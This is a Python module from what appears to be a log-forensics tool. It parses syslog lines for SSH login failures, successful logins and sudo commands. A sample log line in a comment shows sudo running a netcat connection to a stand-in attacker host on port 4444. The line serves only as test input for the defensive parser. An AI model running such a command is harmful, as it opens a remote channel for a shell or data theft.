# path: forensic-x/core/parser.py
from __future__ import annotations

import datetime as dt
import re
from typing import List

from .models import Event


# Example lines:
# Jan 10 02:05:13 server sshd[1234]: Failed password for root from 1.2.3.4 port 5555 ssh2
# Jan 10 02:05:20 server sshd[1234]: Accepted password for root from 1.2.3.4 port 5555 ssh2
# Jan 10 02:05:13 server sudo: root : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/bin/nc attacker.com 4444

AUTH_FAIL_RE = re.compile(
    r"""^\w{3}\s+\d+\s+\d{2}:\d{2}:\d{2}\s+
        (?P<host>\S+)\s+
        sshd\[\d+\]:\s+
        Failed\spassword\sfor\s
        (?P<user>\S+)\sfrom\s
        (?P<ip>\d+\.\d+\.\d+\.\d+)
    """,
    re.VERBOSE,
)

AUTH_OK_RE = re.compile(
    r"""^\w{3}\s+\d+\s+\d{2}:\d{2}:\d{2}\s+
        (?P<host>\S+)\s+
        sshd\[\d+\]:\s+
        Accepted\spassword\sfor\s
        (?P<user>\S+)\sfrom\s
        (?P<ip>\d+\.\d+\.\d+\.\d+)
    """,
    re.VERBOSE,
)

SUDO_RE = re.compile(
    r"""^\w{3}\s+\d+\s+\d{2}:\d{2}:\d{2}\s+
        (?P<host>\S+)\s+
        sudo:\s+
        (?P<user>\S+)\s*:\s*TTY=.*?;\s*PWD=.*?;\s*USER=(?P<target>\S+)\s*;\s*COMMAND=(?P<cmd>.+)$
    """,
    re.VERBOSE,
)


def _parse_syslog_timestamp(line: str, year: int | None = None) -> dt.datetime:
    # syslog style: Jan 10 02:05:13
    # add current year if not given
    if year is None:
        year = dt.datetime.now().year

    prefix = line[:15]  # 'Jan 10 02:05:13'
    return dt.datetime.strptime(f"{year} {prefix}", "%Y %b %d %H:%M:%S")


def parse_log_file(path: str) -> List[Event]:
    events: List[Event] = []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            line = line.rstrip("\n")
            if not line.strip():
                continue

            ts = _parse_syslog_timestamp(line)
            host = "unknown"
            user = ""
            src_ip = None
            event_type = "UNKNOWN"
            command = None

            m = AUTH_FAIL_RE.match(line)
            if m:
                host = m.group("host")
                user = m.group("user")
                src_ip = m.group("ip")
                event_type = "AUTH_FAIL"
            else:
                m = AUTH_OK_RE.match(line)
                if m:
                    host = m.group("host")
                    user = m.group("user")
                    src_ip = m.group("ip")
                    event_type = "AUTH_SUCCESS"
                else:
                    m = SUDO_RE.match(line)
                    if m:
                        host = m.group("host")
                        user = m.group("user")
                        command = m.group("cmd").strip()
                        event_type = "SUDO_CMD"

            events.append(
                Event(
                    ts=ts,
                    host=host,
                    user=user or "unknown",
                    src_ip=src_ip,
                    event_type=event_type,
                    command=command,
                    raw=line,
                )
            )

    return events
